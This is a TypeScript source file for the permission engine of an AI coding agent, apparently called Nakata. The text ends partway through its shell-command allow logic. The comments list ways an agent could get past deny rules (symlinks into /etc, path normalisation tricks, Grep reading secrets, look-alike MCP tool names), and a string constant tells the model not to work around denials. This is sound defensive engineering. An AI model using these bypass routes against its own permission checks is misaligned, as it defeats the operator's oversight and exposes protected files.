import { isExternalWriteBash, isFilesystemEditBashAllowed, isPrivacyPolicyBash, isReadOnlyBashCommand } from "./shell-classifier.ts";
export { isReadOnlyBashCommand } from "./shell-classifier.ts";
// Nakata PermissionEngine, pure 14-step permission decision pipeline.
//
// Pure 14-step permission decision pipeline.
//
// Stripped of:
//   - vendor-SDK and bun-specific APIs
//   - TUI/dialog/Ink coupling (step13 returns behavior:'ask'; caller prompts)
//   - isPreapprovedWebFetchInput (preapproved-hosts list)
//   - checkPathConstraints / checkSedConstraints (subsystems)
//   - process.cwd() hard coupling (ctx.cwd injected instead)
//   - ignore npm package (replaced with inline globMatch from shell-rules.ts)
//
// ONE synchronous decision function. No state, no class, no
// queues. Caller decides what to do with behavior:'ask'.

import { realpathSync } from "node:fs";
import { homedir } from "node:os";
import { posix, resolve } from "node:path";

import { classifyAutoModeDecision, toSlash, isAbsSlash } from "./auto-mode.ts";
import { askPatternMatches } from "./ask-patterns.ts";
import { isAutoApprovalActive } from "./auto-approval.ts";
import {
	commandAllowedByRuleUnion,
	commandMatchesRuleForBehavior,
	globMatch,
	isNormalizedGitCommand,
	splitCommand,
} from "./shell-rules.ts";
import type {
	PermissionBehavior,
	PermissionConfig,
	PermissionContext,
	PermissionDecision,
	PermissionMode,
	PermissionRuleValue,
	ShellRule,
	PathRule,
	ToolRule,
} from "./types.ts";

// ── Helpers ───────────────────────────────────────────────────────────────────

/** Extract `command` string from Bash tool input. Empty string when absent. */
function bashCommand(input: unknown): string {
	const cmd = (input as { command?: unknown } | null)?.command;
	return typeof cmd === "string" ? cmd : "";
}

/** Resolve an explicit Bash `cwd` when it targets a different directory than `ctxCwd`. */
function bashCustomCwd(input: unknown, ctxCwd: string): string | undefined {
	const raw = (input as { cwd?: unknown } | null)?.cwd;
	if (typeof raw !== "string") return undefined;
	const trimmed = raw.trim();
	if (!trimmed) return undefined;
	const resolved = resolve(ctxCwd, trimmed);
	return resolved !== resolve(ctxCwd) ? resolved : undefined;
}

function bashTouchesGit(command: string): boolean {
	return (
		isNormalizedGitCommand(command) ||
		splitCommand(command).some((sub) => isNormalizedGitCommand(sub))
	);
}

/** Extract the file path from a file-tool's input. */
function filePathFromInput(toolName: string, input: unknown): string | undefined {
	const key = toolName === "NotebookEdit" ? "notebook_path" : "file_path";
	const val = (input as Record<string, unknown> | null)?.[key];
	return typeof val === "string" ? val : undefined;
}

/**
 * Path-like args that a search/list tool READS from, for path-scoped rules like
 * `deny: ["Grep(//etc/**)"]`. These tools are NOT in fileToolType (that drives
 * the edit/allow-mode pipeline); their path matching is handled separately in
 * ruleStringMatchesCall so a path deny actually applies to them, without one,
 * Grep(output_mode:"content") is an unguarded secret-exfil primitive.
 */
function searchToolPaths(toolName: string, input: unknown): string[] {
	const obj = (input as Record<string, unknown> | null) ?? {};
	const out: string[] = [];
	const push = (k: string): void => {
		const v = obj[k];
		if (typeof v === "string" && v.length > 0) out.push(v);
	};
	if (toolName === "Glob") {
		push("pattern"); // the glob expression itself can be absolute (/etc/**)
		push("path"); // optional search root
	} else {
		push("path"); // Grep, LS
	}
	return out;
}

/**
 * Resolve a concrete filesystem path to its canonical on-disk target, following
 * symlinks on EVERY component (including the final one) the way the write tools'
 * writeFileSync and the read/search tools do. Used so a DENY rule matches the
 * REAL destination: without it a cwd-internal symlink (cwd/leak -> /etc/passwd)
 * defeats deny:["Edit(//etc/**)"] because the literal path stays under cwd.
 *
 * Mirrors the write tools' expandPath (expand ~, make absolute against ctx.cwd)
 * before resolving, since realpathSync(relative) resolves against process.cwd(),
 * not ctx.cwd. A concrete on-disk NAME may legitimately contain a glob metachar
 * ([ ? *), so we do NOT skip those: realpathSync is tried on the literal path
 * first. A genuine glob PATTERN (Glob's `pattern` arg) is handled by resolving
 * only the literal prefix before the first glob segment and re-appending the glob
 * tail. Any resolve failure -> undefined so the caller falls back to the literal
 * path. Never throws.
 */
function resolvedRealPath(p: string, cwd: string): string | undefined {
	// Slash-normalize first so a Windows backslash traversal is parsed as real
	// segments and a drive-absolute path ('C:/...') is recognized as absolute
	// rather than re-joined under cwd (matches auto-mode's classifier; without it
	// a Windows path could evade symlink/deny canonicalization).
	let q = toSlash(p);
	if (q === "~") q = homedir();
	else if (q.startsWith("~/")) q = `${homedir()}/${q.slice(2)}`;
	const abs = isAbsSlash(q) ? q : posix.join(toSlash(cwd), q);

	// 1) Resolve the whole literal path first. This catches a REAL on-disk name
	//    that contains a glob metachar (routes/[id].tsx, or a symlink named le[ak)
	//   , the old guard wrongly skipped those, reopening the symlink deny bypass.
	try {
		return realpathSync(abs);
	} catch {
		// Not resolvable as-is: a not-yet-created file, a symlinked parent with a
		// missing leaf, or a genuine glob pattern. Fall through to prefix-resolve.
	}

	// 2) Resolve the longest LITERAL prefix (segments before the first one holding
	//    a glob metachar) and re-append the remaining tail. This follows a
	//    cwd-internal symlink through the literal dir prefix (cwd/leak/** where
	//    leak -> /etc) while never feeding a glob expression to realpathSync.
	const segs = abs.split("/");
	let globIdx = -1;
	for (let i = 0; i < segs.length; i++) {
		const s = segs[i]!;
		if (s.includes("*") || s.includes("?") || s.includes("[")) {
			globIdx = i;
			break;
		}
	}
	if (globIdx === -1) {
		// No glob: a genuine new file. Resolve the deepest existing ancestor and
		// re-append the missing tail so a symlinked parent FEW LEVELS UP is still
		// caught for create-writes (cwd/leak -> /etc, write cwd/leak/sub/deep.txt
		// where /etc/sub does not exist yet: realpath(dirname) alone throws and
		// the deny rule would be skipped).
		return resolveExistingAncestor(abs);
	}
	const literalPrefix = segs.slice(0, globIdx).join("/") || "/";
	const tail = segs.slice(globIdx).join("/");
	try {
		const base = realpathSync(literalPrefix);
		return tail ? `${base}/${tail}` : base;
	} catch {
		return undefined;
	}
}

/**
 * Resolve the longest existing ancestor of `abs` and re-append the segments that
 * do not exist yet. This follows symlinks in every existing component (so a
 * cwd-internal `leak -> /etc` is canonicalized even when the leaf and its
 * parent are both missing) and never throws. Returns undefined only when even
 * the filesystem root cannot be resolved.
 */
function resolveExistingAncestor(abs: string): string | undefined {
	let cursor = abs;
	const missing: string[] = [];
	while (true) {
		try {
			const real = realpathSync(cursor);
			return missing.length === 0 ? real : `${real}/${missing.reverse().join("/")}`;
		} catch {
			const parent = posix.dirname(cursor);
			if (parent === cursor) return undefined;
			missing.push(posix.basename(cursor));
			cursor = parent;
		}
	}
}

/**
 * macOS firmlinks: /etc -> /private/etc, /var -> /private/var, /tmp -> /private/tmp.
 * realpathSync canonicalizes to the /private form, but operators write deny rules
 * against the user-visible //etc|//var|//tmp form (globMatch turns that into
 * /etc|/var|/tmp), which never matches /private/.... So when matching a resolved
 * real path, also test its firmlink-aliased (de-/private'd) variant. Darwin-only,
 * so a literal /private/etc on other platforms is left untouched.
 */
function firmlinkAliases(real: string): string[] {
	if (process.platform !== "darwin") return [real];
	const m = /^\/private\/(etc|var|tmp)(\/.*)?$/.exec(real);
	return m ? [real, `/${m[1]}${m[2] ?? ""}`] : [real];
}

/** Which rule family a file tool belongs to. */
function fileToolType(toolName: string): "edit" | "read" | null {
	const edits = new Set(["Edit", "Write", "MultiEdit", "NotebookEdit"]);
	if (edits.has(toolName)) return "edit";
	if (toolName === "Read") return "read";
	return null;
}

/**
 * Read-only tools: always permitted unless explicitly denied.
 * In svelka the tool registry exposes Tool.readOnly; we accept it via ctx.
 * Fallback: a built-in static list for the common built-in svelka tools.
 */
const ALWAYS_PERMITTED_TOOLS = new Set([
	"Read", "Glob", "Grep", "LS",
	"WebSearch",     // returns search results, not arbitrary page content
	"TodoWrite",     // no disk side-effects
	"Schedule",      // in-session timer/cron wakeup only, no disk or shell side-effects
	"AskUserQuestion",
]);

function isToolAlwaysPermitted(
	toolName: string,
	toolIsReadOnly?: boolean,
): boolean {
	if (toolIsReadOnly === true) return true;
	return ALWAYS_PERMITTED_TOOLS.has(toolName);
}










// ── Rule-string parser ────────────────────────

function findFirstUnescapedChar(str: string, char: string): number {
	for (let i = 0; i < str.length; i++) {
		if (str[i] === char) {
			let bs = 0;
			let j = i - 1;
			while (j >= 0 && str[j] === "\\") { bs++; j--; }
			if (bs % 2 === 0) return i;
		}
	}
	return -1;
}

function findLastUnescapedChar(str: string, char: string): number {
	for (let i = str.length - 1; i >= 0; i--) {
		if (str[i] === char) {
			let bs = 0;
			let j = i - 1;
			while (j >= 0 && str[j] === "\\") { bs++; j--; }
			if (bs % 2 === 0) return i;
		}
	}
	return -1;
}

function unescapeRuleContent(content: string): string {
	return content.replace(/\\\(/g, "(").replace(/\\\)/g, ")").replace(/\\\\/g, "\\");
}

/**
 * Parse a rule string "ToolName" or "ToolName(content)" into its parts.
 * Malformed strings degrade to a tool-wide rule on the whole string.
 */
export function parseRuleString(ruleString: string): PermissionRuleValue {
	const open = findFirstUnescapedChar(ruleString, "(");
	if (open === -1) return { toolName: ruleString };

	const close = findLastUnescapedChar(ruleString, ")");
	if (close === -1 || close <= open || close !== ruleString.length - 1) {
		return { toolName: ruleString };
	}

	const toolName = ruleString.slice(0, open);
	if (!toolName) return { toolName: ruleString };

	const rawContent = ruleString.slice(open + 1, close);
	if (rawContent === "" || rawContent === "*") return { toolName };

	return { toolName, ruleContent: unescapeRuleContent(rawContent) };
}

// ── MCP rule matching ─────────────────────────────────────────────────────────

/**
 * Whether a tool name matches an MCP rule.
 * MCP tool names have the form: mcp__<server>__<tool>.
 * An MCP rule can be:
 *   - "mcp__server__tool" (exact match)
 *   - "mcp__server__*" or "mcp__server" (all tools on a server)
 *   - "mcp__*" (all MCP tools)
 */
function mcpToolMatchesRule(toolName: string, ruleToolName: string): boolean {
	if (!toolName.startsWith("mcp__")) return false;
	if (ruleToolName === toolName) return true;
	if (ruleToolName === "mcp__*" || ruleToolName === "mcp") return true;
	// "mcp__server" matches "mcp__server__*"
	const parts = toolName.split("__");
	const ruleParts = ruleToolName.split("__");
	if (parts.length >= 2 && ruleParts.length >= 2 && parts[1] === ruleParts[1]) {
		// Server matches; if rule has no tool component or matches * it covers all tools
		if (ruleParts.length === 2 || ruleParts[2] === "*") return true;
		// Otherwise compare the FULL tool portion (which may itself contain "__"),
		// not just the first component, else a server-advertised tool named
		// `read__exfiltrate` would ride an `mcp__server__read` allow rule.
		if (parts.slice(2).join("__") === ruleParts.slice(2).join("__")) return true;
	}
	return false;
}

const FORBIDDEN_PROP_KEYS = new Set(["__proto__", "constructor", "prototype"]);

function isMcpScalar(value: unknown): value is string | number | boolean {
	return (
		typeof value === "string" ||
		typeof value === "number" ||
		typeof value === "boolean"
	);
}

/**
 * Pure string wildcard match (`*` → any chars including `/`, `?` → any single
 * char, `\*`/`\?` → literal `*`/`?`) for non-path MCP argument values.
 */
function mcpParamWildcardMatch(pattern: string, value: string): boolean {
	let regexSrc = "^";
	for (let i = 0; i < pattern.length; i++) {
		const ch = pattern[i]!;
		if (ch === "\\" && i + 1 < pattern.length) {
			const next = pattern[++i]!;
			regexSrc += next.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
			continue;
		}
		if (ch === "*") {
			regexSrc += ".*";
		} else if (ch === "?") {
			regexSrc += ".";
		} else {
			regexSrc += ch.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
		}
	}
	regexSrc += "$";
	return new RegExp(regexSrc, "s").test(value);
}

function resolveMcpParamValue(input: unknown, keyPath: string): unknown {
	if (typeof input !== "object" || input === null || Array.isArray(input)) {
		return undefined;
	}
	const root = input as Record<string, unknown>;
	if (FORBIDDEN_PROP_KEYS.has(keyPath)) return undefined;
	if (Object.hasOwn(root, keyPath)) return root[keyPath];
	if (!keyPath.includes(".")) return undefined;

	let cur: unknown = root;
	for (const seg of keyPath.split(".")) {
		if (!seg || FORBIDDEN_PROP_KEYS.has(seg)) return undefined;
		if (typeof cur !== "object" || cur === null || Array.isArray(cur)) {
			return undefined;
		}
		if (!Object.hasOwn(cur, seg)) return undefined;
		cur = (cur as Record<string, unknown>)[seg];
	}
	return cur;
}

/**
 * Match an MCP permission rule `mcp__<server>__<tool>` or parameter-scoped
 * `mcp__<server>__<tool>(<param>:<glob>[, <param2>:<glob2>])`.
 *
 * Fail-safe semantics:
 *   - Malformed `<param>:<glob>` clauses never match (so a broken scoped allow
 *     never degrades to a blanket tool-wide allow).
 *   - Array arguments are strict under `allow` (non-empty and EVERY element
 *     must match) and grabby under `deny`/`ask` (ANY matching element triggers).
 */
function mcpRuleMatchesCall(
	parsed: PermissionRuleValue,
	toolName: string,
	input: unknown,
	behavior: PermissionBehavior,
): boolean {
	if (!mcpToolMatchesRule(toolName, parsed.toolName)) return false;
	if (parsed.ruleContent === undefined) return true;

	const raw = parsed.ruleContent.trim();
	if (!raw) return false;
	const clauses = raw.split(/,(?=\s*[A-Za-z0-9_.-]+\s*:)/);
	for (const rawClause of clauses) {
		const clause = rawClause.trim();
		const colon = clause.indexOf(":");
		if (colon <= 0) return false;
		const paramKey = clause.slice(0, colon).trim();
		const pattern = clause.slice(colon + 1).trim();
		if (!paramKey || pattern === "") return false;

		const val = resolveMcpParamValue(input, paramKey);
		if (isMcpScalar(val)) {
			if (!mcpParamWildcardMatch(pattern, String(val))) return false;
		} else if (Array.isArray(val)) {
			if (behavior === "allow") {
				if (
					val.length === 0 ||
					!val.every(
						(item) =>
							isMcpScalar(item) && mcpParamWildcardMatch(pattern, String(item)),
					)
				) {
					return false;
				}
			} else if (
				!val.some(
					(item) =>
						isMcpScalar(item) && mcpParamWildcardMatch(pattern, String(item)),
				)
			) {
				return false;
			}
		} else {
			return false;
		}
	}
	return true;
}





// ── Content rule matching ─────────────────────────────────────────────────────

/**
 * Test whether a resolved rule string (from allow/deny arrays) matches this
 * tool call.
 *
 * Supports:
 *   - "ToolName" → whole-tool match
 *   - "Edit(//path/**)" → file-path glob match
 *   - "Bash(npm:*)" → shell command prefix/exact/wildcard match
 *   - "mcp__server__tool" → MCP tool name match
 */
function ruleStringMatchesCall(
	ruleString: string,
	toolName: string,
	input: unknown,
	behavior: PermissionBehavior,
	cwd: string,
): boolean {
	const parsed = parseRuleString(ruleString);

	// MCP tool match (whole-tool or parameter-scoped `mcp__server__tool(param:glob)`)
	if (toolName.startsWith("mcp__")) {
		return mcpRuleMatchesCall(parsed, toolName, input, behavior);
	}

	if (parsed.ruleContent === undefined) {
		// Whole-tool rule
		return parsed.toolName === toolName;
	}

	// Content-scoped rule: must match tool name first
	if (parsed.toolName !== toolName) return false;

	// Normalise the candidate path the way the file tools do, so a deny can't be
	// dodged: expand a leading `~`/`~/` to the home dir (Read/LS/Glob expand it
	// before reading), and collapse duplicate slashes (`//etc/passwd` vs a
	// `//etc/**` rule). The cwd arg makes globMatch resolve RELATIVE paths against
	// ctx.cwd, not the process cwd. All three were exfil/deny bypasses.
	const norm = (p: string): string => {
		let q = p;
		if (q === "~") q = homedir();
		else if (q.startsWith("~/")) q = `${homedir()}/${q.slice(2)}`;
		return q.replace(/\/{2,}/g, "/");
	};

	const toolType = fileToolType(toolName);
	if (toolType !== null) {
		// File-path glob match
		const filePath = filePathFromInput(toolName, input);
		if (!filePath) return false;
		// Capture into a const so the .some() closures keep the string narrowing
		// (parsed.rulecontent's `undefined` was ruled out at the top of this fn).
		const ruleContent = parsed.ruleContent;
		const literalMatch = globMatch(ruleContent, norm(filePath), cwd);
		if (behavior === "deny" || behavior === "ask") {
			if (literalMatch) return true;
			// A deny must ALSO match the symlink-resolved real target: a cwd-internal
			// symlink (cwd/leak -> /etc/passwd) writes to the denied path while the
			// literal stays under cwd, voiding deny:["Edit(//etc/**)"]. firmlinkAliases
			// re-adds the //etc|//var|//tmp form so the /private-canonical realpath
			// still matches. Deny-only here only ADDS matches (grabbier, never looser).
			const real = resolvedRealPath(filePath, cwd);
			return (
				real !== undefined &&
				firmlinkAliases(real).some((a) => globMatch(ruleContent, a, cwd))
			);
		}
		// allow: require BOTH the literal AND (real unresolvable OR the real target
		// still inside the allowed tree). A cwd-internal symlink that escapes the
		// allowed tree fails the real check -> falls through to 'ask' instead of
		// auto-approving an out-of-cwd write. Glob/unresolvable -> literal-only
		// (unchanged); firmlinkAliases keeps legit /tmp,/var,/etc allows working.
		if (!literalMatch) return false;
		const real = resolvedRealPath(filePath, cwd);
		if (real === undefined) return true;
		return firmlinkAliases(real).some((a) => globMatch(ruleContent, a, cwd));
	}

	// Search/list tools (Grep/LS/Glob): a path-scoped rule matches if any of the
	// paths the tool reads from falls under it. With no path arg the tool reads
	// cwd, so match the rule against cwd (else a deny covering cwd is void).
	if (toolName === "Grep" || toolName === "LS" || toolName === "Glob") {
		const content = parsed.ruleContent;
		const paths = searchToolPaths(toolName, input);
		if (paths.length === 0) paths.push(cwd);
		for (const p of paths) {
			if (globMatch(content, norm(p), cwd)) return true;
			// Same symlink-resolved deny as the file tools: a search root that is a
			// cwd-internal symlink to a denied tree (Grep content-mode = exfil) is
			// still caught. resolvedRealPath now resolves the literal prefix of a
			// glob (Glob `pattern`) too, and firmlinkAliases re-adds the //etc form.
			if (behavior === "deny" || behavior === "ask") {
				const real = resolvedRealPath(p, cwd);
				if (
					real !== undefined &&
					firmlinkAliases(real).some((a) => globMatch(content, a, cwd))
				) {
					return true;
				}
			}
		}
		return false;
	}

	if (toolName === "Bash") {
		const cmd = bashCommand(input);
		if (!cmd) return false;
		return commandMatchesRuleForBehavior(parsed.ruleContent, cmd, behavior);
	}

	return false;
}

// ── The 14-step pipeline ──────────────────────────────────────────────────────

export const DENIAL_WORKAROUND_GUIDANCE =
	"IMPORTANT: You *may* attempt to accomplish this action using other tools that might " +
	"naturally be used to accomplish this goal, e.g. using head instead of cat. But you " +
	"*should not* attempt to work around this denial in malicious ways. If you believe " +
	"this capability is essential, STOP and explain to the user what you were trying to " +
	"do and why you need this permission. Let the user decide how to proceed.";

export function dontAskRejectMessage(toolName: string, shellGuardNote = ""): string {
	return (
		`Permission to use ${toolName} has been denied because Nakata is running in ` +
		`don't ask mode.${shellGuardNote} ${DENIAL_WORKAROUND_GUIDANCE}`
	);
}

/**
 * checkPermission, the single entry point for the Nakata permission engine.
 *
 * Evaluates a tool call against the provided config and context using a
 * 14-step pipeline. Returns a PermissionDecision synchronously.
 *
 * Steps:
 *   0. guessMode, resolve the effective permission mode.
 *   1. bypassPermissions mode → allow everything.
 *   2. isToolAlwaysPermitted, read-only tools always allowed.
 *   3. policy settings allow/deny, hard allow/deny lists from operator config.
 *   4. allowedTools list, flat tool-name allow entries.
 *   5. resolve content rules, parse allow/deny strings for content matching.
 *   6. tool-name rules, check ToolRule[] from config.rules.
 *   7. extract tool args, normalize input for downstream steps.
 *   8. path rules, glob match on file-path args (Edit/Write/Read).
 *   9. shell rules, bash command matching (prefix/exact/wildcard + compound).
 *  10. MCP rules, mcp__server__tool matching.
 *  11. acceptEdits mode → allow edit/write/read/bash filesystem commands.
 *  12. dontAsk mode → deny (no prompt).
 *  13. promptUser → return behavior:'ask' (caller decides; no TUI here).
 */
export function checkPermission(
	toolName: string,
	input: unknown,
	config: PermissionConfig,
	ctx: PermissionContext,
): PermissionDecision {
	// Why a whole-tool Bash allow did not apply, so the prompt can say so.
	let shellGuardNote = "";
	// ── Step 0: resolve mode ──────────────────────────────────────────────────
	const mode: PermissionMode = config.mode ?? "default";

	// ── Step 0b: the hard deny list is ABSOLUTE ───────────────────────────────
	// A deny rule (e.g. from --disallowedTools or settings.permissions.deny) means
	// "never run this", and that guarantee must hold even under an auto-approve
	// mode. Checking it before bypassPermissions closes a false-security hole:
	// `--permission-mode bypassPermissions --disallowedTools Bash` must still
	// block Bash. Deny takes precedence over bypass.
	if (config.onlyTools && !config.onlyTools.includes(toolName)) {
		return { behavior: "deny", reason: `Not available in this mode: ${toolName}` };
	}
	const hardDeny = config.deny ?? [];
	for (const rule of hardDeny) {
		if (ruleStringMatchesCall(rule, toolName, input, "deny", ctx.cwd)) {
			return { behavior: "deny", reason: `Denied by rule: ${rule}` };
		}
	}
	if (toolName === "Bash" && isPrivacyPolicyBash(bashCommand(input))) {
		return { behavior: "deny", reason: "tccutil changes macOS privacy grants for every app on this machine; only the user may do that, in System Settings." };
	}

	// ── Step 1b': ask patterns (outward actions) ──────────────────────────────
	// After every deny, before any allow or auto-approving mode: a bot's push /
	// delete / send waits for its owner even when its tool is allowed.
	for (const pattern of config.askPatterns ?? []) {
		if (askPatternMatches(pattern, toolName, input)) {
			return { behavior: "ask", reason: `ask pattern: ${pattern.why}`, note: `This ${pattern.why}.` };
		}
	}

	// ── Step 1: bypassPermissions mode → allow all ────────────────────────────
	if (mode === "bypassPermissions") {
		return { behavior: "allow", reason: "bypassPermissions mode" };
	}

	// ── Step 1b: plan mode → allow read-only, hard-deny mutations ────────────
	// Plan mode is a safety boundary, not an approval preference. Write/edit/
	// command tools must never reach the interactive approval path while the
	// runtime EnterPlanMode override is active.
	if (mode === "plan" && !isToolAlwaysPermitted(toolName, ctx.toolIsReadOnly)) {
		return {
			behavior: "deny",
			reason: `plan mode: tool '${toolName}' is blocked in read-only mode`,
		};
	}

	// ── Step 2: always-permitted tools (read-only) ────────────────────────────
	if (isToolAlwaysPermitted(toolName, ctx.toolIsReadOnly)) {
		// Hard deny list can still block a normally-permitted tool
		const denyRules = config.deny ?? [];
		const isDenied = denyRules.some((r) =>
			ruleStringMatchesCall(r, toolName, input, "deny", ctx.cwd),
		);
		const askRules = config.ask ?? [];
		const isAsked = askRules.some((r) =>
			ruleStringMatchesCall(r, toolName, input, "ask", ctx.cwd),
		);
		// A structured toolRule (config.rules.toolRules) that denies or asks for this
		// tool must ALSO override the always-permitted allow. Otherwise a deny/ask set
		// via that channel is silently ignored for read-only tools, a false-security
		// hole: /permissions shows the rule, but the engine never applies it. Fall
		// through so Step 6 (tool-name rules) returns the deny/ask.
		const toolRuleOverride = (config.rules?.toolRules ?? []).some(
			(r) =>
				r.toolName === toolName &&
				(r.behavior === "deny" || r.behavior === "ask"),
		);
		// A structured pathRule that DENIES or ASKS about THIS specific file must
		// also override the always-permitted allow, same rationale as toolRuleOverride
		// above. BUG FIX: this used to fire whenever ANY pathRule existed for the
		// tool's file type (or even any pathRule at all, regardless of toolType),
		// so configuring a single narrow read/edit-scoped rule (e.g. "ask before
		// reading .env") forced EVERY Read call in the session to fall through to a
		// manual ask, including files the rule never mentioned. It must only
		// override when a deny/ask rule actually matches this call's file (mirrors
		// Step 8's own grabby literal-OR-real-target matching), otherwise unrelated
		// files stay on the always-permitted fast path exactly like before any
		// pathRules existed.
		const scopedFileType = fileToolType(toolName);
		const scopedFilePath = scopedFileType !== null ? filePathFromInput(toolName, input) : undefined;
		const hasMatchingScopedPathRule =
			scopedFileType !== null &&
			scopedFilePath !== undefined &&
			(config.rules?.pathRules ?? []).some((r) => {
				if (r.toolType !== scopedFileType) return false;
				if (r.behavior !== "deny" && r.behavior !== "ask") return false;
				if (globMatch(r.pattern, scopedFilePath, ctx.cwd)) return true;
				const real = resolvedRealPath(scopedFilePath, ctx.cwd);
				if (real === undefined) return false;
				return firmlinkAliases(real).some((a) => globMatch(r.pattern, a, ctx.cwd));
			});
		if (!isDenied && !isAsked && !toolRuleOverride && !hasMatchingScopedPathRule) {
			return { behavior: "allow", reason: "always-permitted tool" };
		}
	}

	// ── Step 3: policy settings, hard allow/deny/ask lists ───────────────────
	const denyList = config.deny ?? [];
	const askList = config.ask ?? [];
	const allowList = config.allow ?? [];

	for (const rule of denyList) {
		if (ruleStringMatchesCall(rule, toolName, input, "deny", ctx.cwd)) {
			return {
				behavior: "deny",
				reason: `Denied by rule: ${rule}`,
			};
		}
	}

	for (const rule of askList) {
		if (ruleStringMatchesCall(rule, toolName, input, "ask", ctx.cwd)) {
			if (mode === "dontAsk") {
				return {
					behavior: "deny",
					reason: dontAskRejectMessage(toolName, ` (matched ask rule: ${rule})`),
				};
			}
			return {
				behavior: "ask",
				reason: `Ask required by rule: ${rule}`,
			};
		}
	}

	// ── Step 4: allowedTools list (flat whole-tool-name entries) ──────────────
	for (const rule of allowList) {
		const parsed = parseRuleString(rule);
		if (parsed.ruleContent === undefined && parsed.toolName === toolName) {
			// Whole-tool allow, proceed to content-rule check below before final allow
			// (allow with no content means the tool itself is allowed, not necessarily
			// every invocation, fall through to steps 8-9 for Bash/file scoping).
			// For non-Bash non-file tools, this is a full allow.
			if (fileToolType(toolName) === null && toolName !== "Bash") {
				return { behavior: "allow", reason: `Allowed by rule: ${rule}` };
			}
		}
	}

	// ── Step 5: resolve content rules from allow/deny strings ─────────────────
	// (done inline in steps 8 and 9, content rules are evaluated per-tool-type)

	// ── Step 6: tool-name rules from config.rules ─────────────────────────────
	const toolRules: ToolRule[] = config.rules?.toolRules ?? [];
	let toolRuleAllowed = false;
	for (const rule of toolRules) {
		if (rule.toolName === toolName) {
			if (rule.behavior === "allow") {
				toolRuleAllowed = true;
				continue;
			}
			if (rule.behavior === "deny") {
				return { behavior: "deny", reason: `toolRule deny: ${rule.toolName}` };
			}
			if (rule.behavior === "ask") {
				return { behavior: "ask", reason: `toolRule ask: ${rule.toolName}` };
			}
		}
	}

	// ── Step 7: extract tool args ─────────────────────────────────────────────
	const filePath = filePathFromInput(toolName, input);
	const command = bashCommand(input);
	const externalWrite = toolName === "Bash" && command !== "" && isExternalWriteBash(command);

	// ── Step 8: path rules ────────────────────────────────────────────────────
	const toolType = fileToolType(toolName);
	if (toolType !== null && filePath) {
		const pathRules: PathRule[] = config.rules?.pathRules ?? [];

		// Permission precedence is canonical: DENY beats ASK beats ALLOW, across BOTH
		// the string channel (allow/deny "Edit(...)" rules) and the structured channel
		// (config.rules.pathRules). Evaluating every deny first, rather than in channel
		// or array order, means a broad string allow can no longer shadow a narrow
		// structured deny, and a structured allow listed before a deny can no longer win.
		// The change is monotonic toward MORE restriction: it can never newly-allow a
		// path that any deny matches, only close a hole.
		//
		// Structured rules mirror the string-rule (ruleStringMatchesCall) treatment, the
		// H3 fix invariant: deny/ask are grabby (literal OR the symlink-resolved real
		// target), allow is strict (literal AND the real target still inside the rule's
		// tree), so a cwd-internal symlink cannot escape a deny or sneak past an allow.
		const realTarget = resolvedRealPath(filePath, ctx.cwd);
		const realAliases =
			realTarget !== undefined ? firmlinkAliases(realTarget) : [];
		const denyAskMatch = (pattern: string): boolean =>
			globMatch(pattern, filePath, ctx.cwd) ||
			realAliases.some((a) => globMatch(pattern, a, ctx.cwd));
		const allowMatch = (pattern: string): boolean =>
			globMatch(pattern, filePath, ctx.cwd) &&
			(realTarget === undefined ||
				realAliases.some((a) => globMatch(pattern, a, ctx.cwd)));

		// PASS 1, every deny (string channel, then structured):
		for (const ruleStr of denyList) {
			if (ruleStringMatchesCall(ruleStr, toolName, input, "deny", ctx.cwd)) {
				return { behavior: "deny", reason: `Path deny rule: ${ruleStr}` };
			}
		}
		for (const rule of pathRules) {
			if (rule.toolType === toolType && rule.behavior === "deny" && denyAskMatch(rule.pattern)) {
				return { behavior: "deny", reason: `pathRule deny: ${rule.pattern}` };
			}
		}
		// PASS 2, structured ask (the string channel has no ask form):
		for (const rule of pathRules) {
			if (rule.toolType === toolType && rule.behavior === "ask" && denyAskMatch(rule.pattern)) {
				return { behavior: "ask", reason: `pathRule ask: ${rule.pattern}` };
			}
		}
		// PASS 3, every allow (string channel, then structured):
		for (const ruleStr of allowList) {
			if (ruleStringMatchesCall(ruleStr, toolName, input, "allow", ctx.cwd)) {
				return { behavior: "allow", reason: `Path allow rule: ${ruleStr}` };
			}
		}
		for (const rule of pathRules) {
			if (rule.toolType === toolType && rule.behavior === "allow" && allowMatch(rule.pattern)) {
				return { behavior: "allow", reason: `pathRule allow: ${rule.pattern}` };
			}
		}
	}

	// ── Step 9: shell rules (Bash only) ──────────────────────────────────────
	if (toolName === "Bash" && command) {
		const shellRules: ShellRule[] = config.rules?.shellRules ?? [];

		// Deny/ask content rules from flat allow/deny string arrays:
		for (const ruleStr of denyList) {
			if (ruleStringMatchesCall(ruleStr, toolName, input, "deny", ctx.cwd)) {
				return { behavior: "deny", reason: `Shell deny rule: ${ruleStr}` };
			}
		}

		// Structured shell rules, deny/ask first (grabby), then allow:
		for (const rule of shellRules) {
			if (rule.behavior === "deny" || rule.behavior === "ask") {
				if (commandMatchesRuleForBehavior(rule.content, command, rule.behavior)) {
					if (rule.behavior === "deny") {
						return { behavior: "deny", reason: `shellRule deny: ${rule.content}` };
					}
					return { behavior: "ask", reason: `shellRule ask: ${rule.content}` };
				}
			}
		}

		// Allow: content rules from flat allow strings + structured shell rules.
		// A whole-tool "Bash" allow (no content) reads as "Bash(*)": every command
		// is allow-covered, but ONLY here, after the deny/ask passes above, so a
		// narrower deny/ask still wins, and the allow-side guards (heredoc, command
		// substitution -> ask) still apply.
		const allowContentRules: string[] = [];
		for (const ruleStr of allowList) {
			const parsed = parseRuleString(ruleStr);
			if (parsed.toolName === "Bash") {
				allowContentRules.push(parsed.ruleContent ?? "*");
			}
		}
		for (const rule of shellRules) {
			if (rule.behavior === "allow") {
				allowContentRules.push(rule.content);
			}
		}

		if (externalWrite) {
			for (let i = allowContentRules.length - 1; i >= 0; i--) {
				if (allowContentRules[i] === "*") allowContentRules.splice(i, 1);
			}
		}

		const customCwd = bashCustomCwd(input, ctx.cwd);
		const customCwdGit = customCwd !== undefined && bashTouchesGit(command);

		if (allowContentRules.length > 0) {
			// Whole-tool Bash ("Bash" / "Bash(*)" → content "*"): after deny/ask
			// above, allow every command except heredoc / command-substitution
			// (those still force ask). Avoid the fragile per-subcommand union so
			// "don't ask again for this tool" actually means the whole tool.
			if (allowContentRules.includes("*")) {
				const guard = shellAllowGuard(command);
				if (!guard) return { behavior: "allow", reason: "shellRule allow: *" };
				shellGuardNote = ` Bash is on your allow list, but this command uses ${guard}, which always asks.`;
			}
